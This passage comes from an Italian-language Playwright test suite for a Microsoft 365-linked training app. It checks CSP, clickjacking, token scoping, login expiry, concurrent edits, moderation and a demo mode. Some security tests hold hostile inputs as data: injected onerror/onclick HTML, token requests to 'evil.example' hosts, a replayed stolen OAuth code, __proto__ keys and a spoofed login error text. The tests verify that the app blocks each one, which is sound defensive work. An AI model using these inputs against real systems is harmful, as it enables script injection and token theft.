    t(csp === 'blocked' && await d1.p.evaluate(() => /connect-src/.test(document.querySelector('meta[http-equiv="Content-Security-Policy"]').content)), 'Content Security Policy: richieste verso siti non autorizzati bloccate');
    // CSP rigorosa: nessun gestore di eventi scritto nell'HTML, e un HTML iniettato non esegue nulla
    const inlineH = await d1.p.evaluate(async () => {
      const found = new Set();
      for (const t of ['home', 'road', 'learn', 'ai', 'exam', 'contrib']) {
        go(t); await new Promise(r => setTimeout(r, 80));
        document.querySelectorAll('*').forEach(el => { for (const a of el.attributes) if (/^on/i.test(a.name)) found.add(el.tagName + '[' + a.name + ']'); });
      }
      go('home');
      document.body.insertAdjacentHTML('beforeend', '<img id="inj" src="x" onerror="window.__pwn=7"><div id="inj2" onclick="window.__pwn=8"></div>');
      document.getElementById('inj2').click();
      await new Promise(r => setTimeout(r, 300));
      return { found: [...found], pwn: window.__pwn || null };
    });
    t(inlineH.found.length === 0 && !inlineH.pwn, 'CSP rigorosa: nessun onclick nell\'HTML; codice iniettato nella pagina non parte', JSON.stringify(inlineH));
    await ap.evaluate(() => { ADM.goV('users'); ADM.goV('community'); ADM.goV('courses'); });
    const admInline = await ap.evaluate(() => [...document.querySelectorAll('#s-admin *')].filter(el => [...el.attributes].some(a => /^on/i.test(a.name))).length);
    t(admInline === 0, 'CSP rigorosa: nessun onclick nell\'area Admin', String(admInline));
    // Clickjacking: dentro la pagina di un altro sito l'app non si avvia
    const fr = await d1.c.newPage();
    await fr.setContent('<iframe id="f" src="' + BASE + '" style="width:400px;height:400px"></iframe>');
    await fr.waitForTimeout(1500);
    const frTxt = await fr.frames()[1].evaluate(() => document.body.innerText).catch(e => 'ERR ' + e.message);
    t(/Per sicurezza/.test(frTxt), 'dentro un frame di un altro sito l\'app non si avvia', frTxt.slice(0, 120));
    await fr.close();
    // Volume: file community enorme (non si scarica) e autore con troppe domande (se ne tengono 300)
    const many = n => Array.from({ length: n }, (_, i) => ({ id: 'q' + i, q: 'Domanda di volume numero ' + i + ' ' + 'x'.repeat(i % 7) + '?', opts: ['a', 'b', 'c', 'd'], ans: 0, d: 1 + (i % 7) }));
    mock.putFile('site', 'KPAcademy/community/acd/oid-big.json', { v: 1, qs: many(400).map(q => Object.assign(q, { q: q.q + ' ' + 'y'.repeat(900) })) });
    mock.putFile('site', 'KPAcademy/community/acd/oid-tanti.json', { v: 1, qs: many(450) });
    const bigId = mock.st.drives.site['KPAcademy/community/acd/oid-big.json'].id;
    const nLog = mock.st.log.length;
    await syncNow(d1.p);
    const vol = await d1.p.evaluate(() => ({ big: CQX.filter(q => /^oid-big:/.test(q.id)).length, tanti: CQX.filter(q => /^oid-tanti:/.test(q.id)).length }));
    const bigDl = mock.st.log.slice(nLog).some(x => x.kind === 'graph' && x.path.includes('/items/' + bigId + '/content'));
    t(vol.big === 0 && !bigDl && vol.tanti === 300, 'community: file troppo grande non scaricato, al massimo 300 domande per autore', JSON.stringify(Object.assign(vol, { bigDl })));
    // Blocca autore: nessuna domanda di Marco arriva più, anche con id o testo nuovi
    await ap.evaluate(() => ADM.load());
    await ap.waitForFunction(() => !ADM.A.loading);
    await ap.evaluate(() => { ADM.setCourseA('acd'); ADM.goV('community'); });
    await ap.waitForFunction(() => ADM.A.community.some(f => f.owner === 'oid-marco'));
    t(/troppo grande/.test(await html(ap, '#adm-main')), 'admin: file community troppo grande segnalato');
    await ap.click('button[data-oid="oid-marco"]');
    await ap.waitForFunction(() => (ADM.A.mod.blocked || []).includes('oid-marco'));
    for (let i = 0; i < 50 && !((mock.file('site', 'KPAcademy/admin/moderazione-acd.json') || {}).blocked || []).includes('oid-marco'); i++) await ap.waitForTimeout(100);
    mock.putFile('site', 'KPAcademy/community/acd/oid-marco.json', { v: 1, qs: [{ id: 'nuova', q: 'Domanda di Marco riscritta con un id nuovo?', opts: ['a', 'b', 'c', 'd'], ans: 0, d: 2 }] });
    await syncNow(d1.p);
    const blk = await d1.p.evaluate(() => CQX.filter(q => /^oid-marco:/.test(q.id)).length);
    t(blk === 0 && (mock.file('site', 'KPAcademy/admin/moderazione-acd.json').blocked || []).includes('oid-marco') && /Sblocca autore/.test(await html(ap, '#adm-main')),
      'moderazione: "Blocca autore" ferma anche le domande nuove o riscritte', String(blk));
    mock.st.drives.site['KPAcademy/community/acd/oid-big.json'].body = '{"qs":[]}';
    // demo: true dimenticato in config.js con Microsoft 365 configurato: la demo NON parte
    const cfgSave = cfgOverride;
    cfgOverride = cfgOverride.replace('demo: false', 'demo: true');
    const d5 = await device();
    const demoOff = await d5.p.evaluate(() => ({ demo: !!window.KP_DEMO, login: !!document.getElementById('ms-login'), bar: !!document.getElementById('demo-bar') }));
    t(cfgOverride.includes('demo: true') && !demoOff.demo && demoOff.login && !demoOff.bar, 'demo: true ignorato quando il collegamento Microsoft 365 è configurato', JSON.stringify(demoOff));
    await d5.c.close();
    cfgOverride = cfgSave;
    // Il token va solo a Microsoft Graph: un indirizzo completo di un altro sito (es. nextLink manomesso) è rifiutato
    const nReq = mock.st.log.length;
    const gx = await d1.p.evaluate(() => Promise.all(['https://evil.example/v1.0/me', 'https://graph.microsoft.com.evil.example/v1.0/me'].map(u => Cloud.graph(u).then(() => 'sent', e => e.code || 'err'))));
    t(gx.every(x => x === 'bad_url') && mock.st.log.length === nReq, 'token di accesso mai inviato a indirizzi diversi da Microsoft Graph', JSON.stringify(gx));
    // Login lasciato a metà da più di 10 minuti: la risposta non viene più accettata
    const d6 = await device();
    const nTok = mock.st.log.filter(x => x.kind === 'token').length;
    await d6.p.evaluate(() => localStorage.setItem('apc_pkce', JSON.stringify({ v: 'verif-vecchio', s: 'st-vecchio', t: Date.now() - 11 * 60000 })));
    await d6.p.goto(BASE + '?code=codice-rubato&state=st-vecchio');
    await d6.p.waitForTimeout(800);
    const old = await d6.p.evaluate(() => ({ acct: !!Cloud.account(), login: !!document.getElementById('ms-login'), url: location.search }));
    t(!old.acct && old.login && !old.url && mock.st.log.filter(x => x.kind === 'token').length === nTok, 'login: risposta arrivata dopo più di 10 minuti rifiutata', JSON.stringify(old));
    await d6.c.close();
    // Due amministratori modificano le assegnazioni insieme: nessuna modifica va persa (controllo di versione eTag)
    await ap.evaluate(() => ADM.load());
    await ap.waitForFunction(() => !ADM.A.loading);
    await ap.evaluate(() => { ADM.goV('courses'); });
    const race = await ap.evaluate(async () => {
      const orig = Cloud.readAssignments; let first = true;
      Cloud.readAssignments = async function () {
        const d = await orig();
        if (first) { first = false; const other = await orig(); other.groups.push({ id: 'g-altro', name: 'Gruppo di un altro admin', members: [] }); await Cloud.writeAssignments(other); }
        return d;
      };
      document.getElementById('as-course').value = 'acd';
      document.getElementById('as-to').value = 'user';
      document.getElementById('as-user').value = 'nuovo@contoso.com';
      ADM.addAssign();
      for (let i = 0; i < 50 && !(ADM.A.asg.assignments || []).some(a => a.to && a.to.id === 'nuovo@contoso.com'); i++) await new Promise(r => setTimeout(r, 100));
      Cloud.readAssignments = orig;
      return { err: ADM.A.err };
    });
    const asgF = mock.file('site', 'KPAcademy/admin/assegnazioni.json');
    t(!race.err && asgF.groups.some(g => g.id === 'g-altro') && asgF.assignments.some(a => a.to && a.to.id === 'nuovo@contoso.com') && !('_etag' in asgF),
      'assegnazioni: due amministratori che salvano insieme non si cancellano le modifiche', JSON.stringify({ race, groups: asgF.groups.map(g => g.id) }));
    const st412 = await ap.evaluate(async () => { const d = await Cloud.readAssignments(); d._etag = '"vecchio"'; return Cloud.writeAssignments(d).then(() => 'scritto', e => e.code); });
    t(st412 === 'conflict', 'assegnazioni: salvataggio su una versione vecchia rifiutato', st412);
    // Chiavi come __proto__ / constructor nelle statistiche errori non falsano l'area Admin
    await ap.evaluate(() => { ADM.A.all.push({ id: 'p', oid: 'oid-p', upn: 'p@contoso.com', course: 'acd', name: 'P', data: { last: '2026-12-01', er: JSON.parse('{"__proto__":9,"constructor":4,"toString":3,"L1a":2}') } }); ADM.setCourseA('acd'); ADM.goV('errors'); });
    const errH = await html(ap, '#adm-main');
    t(!/constructor|__proto__|toString|NaN/.test(errH) && typeof ({}).toString === 'function', 'admin: chiavi speciali nelle statistiche errori ignorate', errH.slice(0, 200));
    await ap.evaluate(() => { ADM.A.all = ADM.A.all.filter(r => r.id !== 'p'); });
    // Approvazione preventiva (config.js communityApproval: true): le domande arrivano ai colleghi solo dopo l'ok dell'admin
    await Promise.all([d1.p, ap].map(p => p.evaluate(() => { Cloud.cfg.communityApproval = true; })));
    await syncNow(d1.p);
    const pend = await d1.p.evaluate(() => CQX.length);
    await ap.evaluate(() => ADM.load());
    await ap.waitForFunction(() => !ADM.A.loading);
    await ap.evaluate(() => { ADM.setCourseA('acd'); ADM.goV('community'); });
    await ap.waitForSelector('button[data-a="admApprove"][data-qid^="oid-tanti:q0#"]');
    t(/in attesa/.test(await html(ap, '#adm-main')), 'approvazione: l\'admin vede le domande in attesa');
    await ap.click('button[data-a="admApprove"][data-qid^="oid-tanti:q0#"]');
    for (let i = 0; i < 50 && !((mock.file('site', 'KPAcademy/admin/moderazione-acd.json') || {}).approved || []).some(k => k.indexOf('oid-tanti:q0#') === 0); i++) await ap.waitForTimeout(100);
    await d1.p.evaluate(() => localStorage.removeItem('apc_lastsync'));
    await syncNow(d1.p);
    const appr = await d1.p.evaluate(() => CQX.map(q => q.id));
    t(pend === 0 && appr.length === 1 && appr[0] === 'oid-tanti:q0' && (mock.file('site', 'KPAcademy/admin/moderazione-acd.json').blocked || []).includes('oid-marco'),
      'approvazione: senza ok nessuna domanda arriva ai colleghi; dopo "Approva" arriva solo quella', JSON.stringify({ pend, appr }));
    // L'approvazione vale per il contenuto: se l'autore cambia la domanda dopo l'ok, torna in attesa
    const tanti = mock.file('site', 'KPAcademy/community/acd/oid-tanti.json');
    tanti.qs[0] = Object.assign({}, tanti.qs[0], { q: 'Domanda approvata e poi cambiata dall\'autore?', ans: 2 });
    mock.putFile('site', 'KPAcademy/community/acd/oid-tanti.json', tanti);
    await syncNow(d1.p);
    const apprEdit = await d1.p.evaluate(() => CQX.map(q => q.id));
    await ap.evaluate(() => ADM.load());
    await ap.waitForFunction(() => !ADM.A.loading);
    await ap.evaluate(() => { ADM.setCourseA('acd'); ADM.goV('community'); });
    await ap.waitForSelector('button[data-a="admApprove"][data-qid^="oid-tanti:q0#"]');
    const apprAdm = await ap.$eval('button[data-a="admApprove"][data-qid^="oid-tanti:q0#"]', b => b.textContent);
    t(apprEdit.length === 0 && apprAdm === 'Approva',
      'approvazione: domanda modificata dopo l\'ok non arriva ai colleghi e torna in attesa', JSON.stringify(apprEdit));
    await Promise.all([d1.p, ap].map(p => p.evaluate(() => { Cloud.cfg.communityApproval = false; })));
    // Elementi doppi della stessa persona nell'elenco: segnalati all'admin (uno potrebbe essere scritto da un altro)
    const dupRows = await ap.evaluate(() => Cloud.summariesFrom([
      { id: '1', lastModifiedDateTime: '2026-12-01T00:00:00Z', createdBy: { user: { id: 'oid-x', email: 'x@contoso.com' } }, fields: { Title: 'x@contoso.com', Percorso: 'acd', Dati: '{"xp":1}' } },
      { id: '2', lastModifiedDateTime: '2026-12-02T00:00:00Z', createdBy: { user: { id: 'oid-x', email: 'x@contoso.com' } }, fields: { Title: 'x@contoso.com', Percorso: 'acd', Dati: '{"xp":999}' } },
      { id: '3', lastModifiedDateTime: '2026-12-02T00:00:00Z', createdBy: { user: { id: 'oid-y', email: 'y@contoso.com' } }, fields: { Title: 'y@contoso.com', Percorso: 'acd', Dati: '{"xp":5}' } }]));
    t(dupRows.length === 2 && dupRows.find(r => r.oid === 'oid-x').suspect && dupRows.find(r => r.oid === 'oid-x').dup && !dupRows.find(r => r.oid === 'oid-y').suspect,
      'admin: più elementi della stessa persona segnalati come sospetti', JSON.stringify(dupRows.map(r => [r.oid, r.suspect, r.dup])));
    // Il riepilogo dell'admin si cerca per autore Microsoft, non per Title (l'admin vede gli elementi di tutti)
    const evilItem = { id: 'evil', createdBy: 'oid-luca', mod: new Date().toISOString(), fields: { Title: 'admin@contoso.com', Percorso: 'acd', Nome: 'Luca', Dati: '{"esca":1}' } };
    mock.st.items.unshift(evilItem);
    await ap.evaluate(() => { localStorage.removeItem('apc_spitems'); return Cloud.upsertSummary('acd', { v: 1, xp: 7 }); });
    t(evilItem.fields.Dati === '{"esca":1}' && mock.st.items.some(it => it.createdBy === 'oid-admin' && /"xp":7/.test(it.fields.Dati || '')),
      'riepilogo: un elemento creato da un collega con l\'indirizzo dell\'admin non viene usato', evilItem.fields.Dati);
    mock.st.items.splice(mock.st.items.indexOf(evilItem), 1);
    // File community proprio riscritto da un altro (o cancellato): l'app lo ripubblica alla sincronizzazione
    await d1.p.evaluate(() => { UQ.push({ id: 'rip1', q: 'Domanda da ripubblicare se il file sparisce?', opts: ['a', 'b', 'c', 'd'], ans: 1, d: 3, date: '' }); saveUQ(); });
    await syncNow(d1.p);
    mock.putFile('site', 'KPAcademy/community/acd/oid-anna.json', { v: 1, qs: [] }, 'oid-marco');
    await syncNow(d1.p);
    const annaF = mock.st.drives.site['KPAcademy/community/acd/oid-anna.json'];
    const okRewrite = annaF && annaF.by === 'oid-anna' && JSON.parse(annaF.body).qs.some(q => q.id === 'rip1');
    delete mock.st.drives.site['KPAcademy/community/acd/oid-anna.json'];
    await syncNow(d1.p);
    const annaF2 = mock.st.drives.site['KPAcademy/community/acd/oid-anna.json'];
    t(okRewrite && annaF2 && JSON.parse(annaF2.body).qs.some(q => q.id === 'rip1'), 'community: file proprio riscritto da altri o cancellato viene ripubblicato', JSON.stringify({ okRewrite, by: annaF && annaF.by }));
    await d1.p.evaluate(() => { S.uqDel.push('rip1'); saveS(); UQ = UQ.filter(q => q.id !== 'rip1'); saveUQ(); });
    await syncNow(d1.p);
    // Messaggio di errore di login in un link preparato da altri (senza un login partito dall'app): non compare
    const sp = await d1.c.newPage();
    await sp.goto(BASE + '?error=access_denied&error_description=CHIAMA-IL-NUMERO-123&state=falso');
    await sp.waitForTimeout(1500);
    const spTxt = await sp.evaluate(() => document.body.innerText + ' ' + location.search);
    t(!/CHIAMA-IL-NUMERO/.test(spTxt), 'login: errore con testo scritto da altri (state non valido) non mostrato', spTxt.slice(0, 120));
    await sp.close();
    // PC condiviso: "Esci e cancella da questo dispositivo" (salva su OneDrive TUTTI i percorsi, non solo quello aperto)
    await d2.p.evaluate(() => localStorage.setItem('apc_v9_onb-test', JSON.stringify({ xp: 30, streak: 1, ls: ['1.1'], ch: [], earned: [], owner: 'oid-luca' })));
    await doLesson(d2.p, 1, '1.1', false);
    await d2.p.evaluate(() => go('home'));
    await d2.p.click('text=ESCI');
    await Promise.all([d2.p.waitForURL(u => /^http:\/\/127\.0\.0\.1/.test(String(u)) && mock.st.log.some(x => x.kind === 'logout'), { timeout: 15000 }), d2.p.click('#out-wipe')]);
    await d2.p.waitForLoadState('networkidle');
    await d2.p.waitForSelector('#ms-login');
    const wiped = await d2.p.evaluate(() => ({ keys: Object.keys(localStorage).filter(k => /^apc_/.test(k) && !['apc_theme', 'apc_dev'].includes(k)), ls: S.ls.length, owner: S.owner || null,
      uq: localStorage.getItem('apc_uq'), lucaLeft: Object.keys(localStorage).some(k => /luca|oid-luca/.test(localStorage.getItem(k) || '')) }));
    const lucaSaved = mock.file('me:oid-luca', 'progressi/acd.json');
    const lucaOnb = mock.file('me:oid-luca', 'progressi/onb-test.json');
    t(lucaOnb && lucaOnb.s.ls.includes('1.1') && lucaOnb.s.xp >= 30, '"Esci e cancella": salvati anche i progressi degli altri percorsi', JSON.stringify(lucaOnb && lucaOnb.s));
    t(wiped.ls === 0 && !wiped.owner && !wiped.lucaLeft && !wiped.keys.includes('apc_auth') && lucaSaved.s.ls.includes('1.1') && mock.st.log.some(x => x.kind === 'logout' && x.hint === 'luca@contoso.com'),
      '"Esci e cancella": progressi salvati su OneDrive, tolti dal browser, sessione Microsoft chiusa', JSON.stringify(wiped) + JSON.stringify(lucaSaved && lucaSaved.s.ls) + JSON.stringify(mock.st.log.filter(x => x.kind === 'logout')));

    t(mErr.length === 0, 'nessun errore JS (app e admin)', mErr.join(' | '));
    await Promise.all([d1.c.close(), d2.c.close(), ad.close()]);
    cfgOverride = null; contentOverride = null;
  }

  // ── 14. MODALITÀ DEMO: persone fittizie, Microsoft 365 simulato nel browser, dati di esempio ──
  {
    const t = (cond, label, detail) => cond ? ok('DEMO: ' + label) : ko('DEMO: ' + label, detail);
    const dErr = [], msReq = [];
    const c = await browser.newContext({ serviceWorkers: 'block', viewport: { width: 390, height: 844 } });
    c.on('request', r => { if (/microsoftonline|graph\.microsoft/.test(r.url())) msReq.push(r.url()); });
    // stesso sito pubblicato su un dominio vero: ?demo non deve attivare nulla
    await c.route('https://kp.example.com/**', route => {
      let u = new URL(route.request().url()).pathname; if (u.endsWith('/')) u += 'index.html';
      const f = path.join(__dirname, path.normalize(u));
      if (!f.startsWith(__dirname) || !fs.existsSync(f)) return route.fulfill({ status: 404, body: '' });
      route.fulfill({ status: 200, contentType: MIME[path.extname(f)] || 'application/octet-stream', body: fs.readFileSync(f) });
    });
    const p = await c.newPage();
    p.on('pageerror', e => dErr.push(e.message));
    p.on('dialog', d => d.accept());
    await p.goto('https://kp.example.com/?demo', { waitUntil: 'networkidle' });
    t(await p.evaluate(() => window.KP_DEMO === false && !document.getElementById('demo-bar') && !document.getElementById('cloud-card')), 'su un sito pubblicato ?demo è ignorato (serve demo: true in config.js)');

    await p.goto(BASE + '?demo', { waitUntil: 'networkidle' });
    t(await p.evaluate(() => window.KP_DEMO === true && !!document.getElementById('demo-bar') && !/demo/.test(location.search)), 'da questo PC ?demo attiva la fascia "Modalità demo" (e sparisce dall\'indirizzo)');
    await p.reload({ waitUntil: 'networkidle' });
    t(await p.evaluate(() => window.KP_DEMO === true), 'la demo resta attiva ricaricando la pagina');
    await doLessonD(p, 1, '1.1');
    await p.evaluate(() => go('home'));
    await p.click('#ms-login');
    const nUsers = await p.$$eval('#demo-pick .demo-u', b => b.length);
    t(nUsers === 6 && (await html(p, '#demo-pick')).includes('admin'), 'login: scelta tra 6 persone fittizie (una amministratrice)', String(nUsers));
    await ss(p, '11-demo-login');
    await Promise.all([p.waitForNavigation({ waitUntil: 'networkidle' }), p.click('[data-oid="demo-sara"]')]);
    await p.waitForFunction(() => CLOUD && CLOUD.last > 0 && !CLOUD.busy, null, { timeout: 15000 });
    const sara = await p.evaluate(() => ({ card: document.getElementById('cloud-card').innerText, ls: S.ls.length, has11: S.ls.includes('1.1'), ex: S.ex.length, asg: JSON.parse(localStorage.getItem('apc_assign') || '[]'), cqx: CQX.map(q => q.author) }));
    t(sara.card.includes('Sara Conti') && sara.card.includes('Sincronizzato'), 'accesso simulato: nome e "Sincronizzato" in Home', sara.card);
    t((await p.textContent('#hello')) === 'Ciao Sara 👋', 'Home: saluto con il nome della persona', await p.textContent('#hello'));
    t(sara.ls >= 12 && sara.ex === 1, 'i progressi di esempio della persona arrivano dal OneDrive simulato', JSON.stringify(sara));
    t(sara.asg.length === 2 && sara.asg[0].course === 'acd' && sara.asg[0].due && sara.asg[1].course === 'onboarding-alfa', 'due percorsi assegnati al suo gruppo (certificazione + onboarding di esempio), con scadenza', JSON.stringify(sara.asg));
    const hc = await p.evaluate(() => { const b = document.getElementById('hdr-crs'); return { vis: !b.hidden, txt: b.textContent, n: COURSE_IDS.length }; });
    t((await html(p, '#s-home')).includes('TI È STATO ASSEGNATO'), 'Home: scheda "Ti è stato assegnato" per l\'altro percorso');
    t(hc.vis && hc.n === 2 && /Associate Developer/.test(hc.txt), 'cambio percorso visibile nell\'intestazione quando i percorsi sono più di uno', JSON.stringify(hc));
    t(sara.cqx.length === 3 && !sara.cqx.includes('Sara Conti'), 'domande dei colleghi scaricate (senza le proprie e senza quella nascosta)', JSON.stringify(sara.cqx));
    await ss(p, '12-demo-home');
    // una domanda condivisa e una lezione nuova finiscono nel "SharePoint" simulato
    await p.evaluate(() => { UQ.push({ id: 'hdemo1', q: 'Domanda demo dal test automatico?', opts: ['a', 'b', 'c', 'd'], ans: 2, d: 3, date: '' }); saveUQ(); });
    const nextL = await p.evaluate(() => { for (const c of EXCH) { const l = c.lessons.find(x => !S.ls.includes(x.id)); if (l) return [c.id, l.id]; } });
    await doLessonD(p, nextL[0], nextL[1]);
    await p.evaluate(() => cloudSync(true)); await p.waitForFunction(() => !CLOUD.busy);
    const dbs = await p.evaluate(() => { const d = KPDemo.db(); const it = d.list.find(x => x.createdBy === 'demo-sara' && x.fields.Percorso === 'acd'); return { sum: JSON.parse(it.fields.Dati), prog: d.files['me:demo-sara']['progressi/acd.json'], com: d.files.site['KPAcademy/community/acd/demo-sara.json'] }; });
    t(dbs.prog.s.ls.length === dbs.sum.ls.length && dbs.sum.ls.length > sara.ls && dbs.com.qs.some(q => q.id === 'hdemo1'), 'sincronizzazione: progressi, riepilogo per l\'admin e domanda condivisa salvati', JSON.stringify({ p: dbs.prog.s.ls.length, s: dbs.sum.ls.length }));

    // cambio percorso dall'intestazione: onboarding di esempio, senza esame
    await p.click('#hdr-crs');
    await Promise.all([p.waitForNavigation({ waitUntil: 'networkidle' }), p.click('[data-course="onboarding-alfa"]')]);
    await p.waitForFunction(() => CLOUD && CLOUD.last > 0 && !CLOUD.busy, null, { timeout: 15000 });
    const sw = await p.evaluate(() => ({ cid: CID, ls: S.ls.length, exam: getComputedStyle(document.querySelector('[data-t="exam"]')).display }));
    t(sw.cid === 'onboarding-alfa' && sw.ls === 4 && sw.exam === 'none', 'percorso di onboarding aperto con i progressi di esempio (senza esame)', JSON.stringify(sw));
    // layout desktop: menu laterale e contenuto largo; su mobile resta la barra in basso
    await p.setViewportSize({ width: 1440, height: 900 });
    await p.evaluate(() => { go('home'); });
    const lay = await p.evaluate(() => { const n = document.querySelector('.nav').getBoundingClientRect(), sc = document.querySelector('.screen.active').getBoundingClientRect(), cols = getComputedStyle(document.querySelector('#s-home .hm')).gridTemplateColumns.split(' ').length;
      return { navW: Math.round(n.width), navH: Math.round(n.height), navLeft: Math.round(n.left), scW: Math.round(sc.width), cols: cols, over: document.documentElement.scrollWidth > innerWidth }; });
    t(lay.navLeft === 0 && lay.navW < 260 && lay.navH > 500 && lay.scW > 1000 && lay.cols === 2 && !lay.over, 'desktop: menu laterale, contenuto su due colonne, niente scorrimento orizzontale', JSON.stringify(lay));
    await ss(p, '14-demo-desktop');
    await p.setViewportSize({ width: 390, height: 844 });
    const mob = await p.evaluate(() => { const n = document.querySelector('.nav').getBoundingClientRect(); return { bottom: Math.round(innerHeight - n.bottom), w: Math.round(n.width), h: Math.round(n.height) }; });
    t(mob.bottom === 0 && mob.w === 390 && mob.h < 90, 'mobile: barra di navigazione in basso come prima', JSON.stringify(mob));
    await p.evaluate(() => setCourse('acd')).catch(() => {}); await p.waitForLoadState('networkidle');
    // Sezione Admin nella stessa app: Sara non è admin, Giulia sì
    await p.setViewportSize({ width: 1280, height: 900 });
    await p.waitForFunction(() => document.querySelector('[data-t="admin"]') && typeof CLOUD !== 'undefined' && CLOUD && CLOUD.last > 0 && !CLOUD.busy, null, { timeout: 15000 });
    t(await p.evaluate(() => document.querySelector('[data-t="admin"]').hidden && !window.ADM) && !!(await p.$('#demo-who')), 'Admin: chi non è amministratore non vede la sezione Admin, e può cambiare persona');
    await p.click('#demo-who');
    await Promise.all([p.waitForNavigation({ waitUntil: 'networkidle' }), p.click('[data-oid="demo-giulia"]')]);
    await p.click('[data-t="admin"]');
    await p.waitForFunction(() => window.ADM && ADM.A.loaded && !ADM.A.loading, null, { timeout: 15000 });
    const adm = await p.evaluate(() => {
      const ms = ADM.A.rows.map(ADM.metrics), by = n => ms.find(x => x.name.startsWith(n) || x.upn.startsWith(n));
      const er = {}; ADM.A.rows.forEach(r => Object.keys((r.data || {}).er || {}).forEach(k => { er[k] = 1; }));
      const keys = Object.keys(er);
      return { n: ms.length, giulia: !!by('Giulia'), luca: by('Luca'), davide: by('davide'), marco: by('Marco'), elena: by('Elena'), mapped: keys.filter(k => ADM.QMAP[k] || ADM.CQMAP[k]).length, keys: keys.length,
        com: ADM.A.community.reduce((a, f) => a + f.qs.length, 0), hidden: ADM.A.mod.hidden.length, groups: ADM.A.asg.groups.length };
    });
    t(adm.n === 6 && adm.giulia && adm.davide.pending && adm.luca.late && adm.marco.ep && adm.elena.prg === 100, 'Admin: 5 persone di esempio (una non iniziata, una in ritardo, simulazioni superate, percorso completato) più Giulia, che studia dalla stessa app', JSON.stringify(adm));
    t(adm.keys > 10 && adm.mapped === adm.keys, 'Admin: errori di esempio collegati alle domande vere del percorso', adm.mapped + '/' + adm.keys);
    t(adm.com === 6 && adm.hidden === 1 && adm.groups === 1, 'Admin: domande community da moderare (una già nascosta) e un gruppo', JSON.stringify(adm));
    const onb = await p.evaluate(() => { ADM.setCourseA('onboarding-alfa'); const ms = ADM.A.rows.map(ADM.metrics); const r = { opts: document.querySelectorAll('#course-sel option').length, n: ms.length, prg: ms.map(x => x.prg).sort().join() }; ADM.setCourseA('acd'); return r; });
    t(onb.opts === 2 && onb.n >= 2 && /100/.test(onb.prg), 'Admin: anche il percorso di onboarding di esempio, con i suoi progressi', JSON.stringify(onb));
    await ss(p, '13-demo-admin');
    // moderazione e assegnazione salvate nel SharePoint simulato
    await p.evaluate(() => ADM.toggleHide('demo-sara:hdemo1'));
    await p.waitForFunction(() => KPDemo.db().files.site['KPAcademy/admin/moderazione-acd.json'].hidden.includes('demo-sara:hdemo1'));
    await p.evaluate(() => ADM.goV('courses'));
    await p.selectOption('#as-to', 'user'); await p.fill('#as-user', 'elena.galli@keypartner.example');
    await p.click('#as-add');
    await p.waitForFunction(() => KPDemo.db().files.site['KPAcademy/admin/assegnazioni.json'].assignments.length === 4);
    ok('DEMO: Admin: moderazione e nuova assegnazione salvate');
    // nessuna tabella esce dal suo riquadro, su desktop e su telefono
    for (const [w, h] of [[1280, 800], [1024, 768], [390, 844]]) {
      await p.setViewportSize({ width: w, height: h });
      const over = [];
      for (const v of ['overview', 'users', 'errors', 'community', 'courses', 'user']) {
        await p.evaluate(v => { if (v === 'user') ADM.openUser('marco.bianchi@keypartner.example'); else ADM.goV(v); }, v);
        const bad = await p.evaluate(() => document.documentElement.scrollWidth > innerWidth || [...document.querySelectorAll('#s-admin table')].some(t => { const box = (t.closest('.wide') || t.closest('.card')).getBoundingClientRect(), r = t.getBoundingClientRect(); return !t.closest('.wide') && r.right > box.right + 1; })
          || (document.querySelector('#users') && document.querySelector('#users').closest('.wide').scrollWidth > document.querySelector('#users').closest('.wide').clientWidth + 1));
        if (bad) over.push(w + ':' + v);
      }
      t(over.length === 0, 'Admin ' + w + ' px: tabelle dentro i riquadri (Utenti senza scorrimento)', over.join(' '));
    }
    await p.setViewportSize({ width: 1280, height: 900 });
    // Ricomincia: dati di esempio ricreati, accesso e progressi locali cancellati
    await Promise.all([p.waitForNavigation({ waitUntil: 'networkidle' }), p.click('#demo-reset')]);
    const rs = await p.evaluate(() => ({ signed: Cloud.signedIn(), asg: KPDemo.db().files.site['KPAcademy/admin/assegnazioni.json'].assignments.length, v9: localStorage.getItem('apc_v9'), theme: localStorage.getItem('apc_theme') }));
    t(!rs.signed && rs.asg === 3 && (rs.v9 === null || (JSON.parse(rs.v9).ls.length === 0 && JSON.parse(rs.v9).xp === 0)), '"Ricomincia la demo" ripristina i dati di esempio', JSON.stringify(rs));
    await p.goto(BASE + '?demo=0', { waitUntil: 'networkidle' });
    t(await p.evaluate(() => window.KP_DEMO === false && !document.getElementById('demo-bar') && !document.getElementById('cloud-card')), '?demo=0 spegne la demo: l\'app torna solo locale');
    t(msReq.length === 0, 'nessuna richiesta a Microsoft', msReq.slice(0, 3).join(' '));
    t(dErr.length === 0, 'nessun errore JS', dErr.join(' | '));
    await c.close();
  }
  async function doLessonD(p, ch, id) {
    await p.evaluate(([ch, id]) => {
      go('learn'); oLs(ch, id);
      const cid = 'lq' + id.replace('.', ''), s = QS[cid];
      for (let i = 0; i < s.qs.length; i++) { const q = s.qs[s.idx]; qPick(cid, q.ans); qNext(cid); }
    }, [ch, id]);
  }

  server.close();

  await browser.close();

  console.log('\n────────────────────────────────');
  console.log(`PASS: ${pass}  FAIL: ${fail}  WARN: ${warns.length}`);
  if (warns.length) { console.log('Warnings:'); warns.forEach(w => console.log('  ⚠️ ', w)); }
  process.exit(fail > 0 ? 1 : 0);
})();
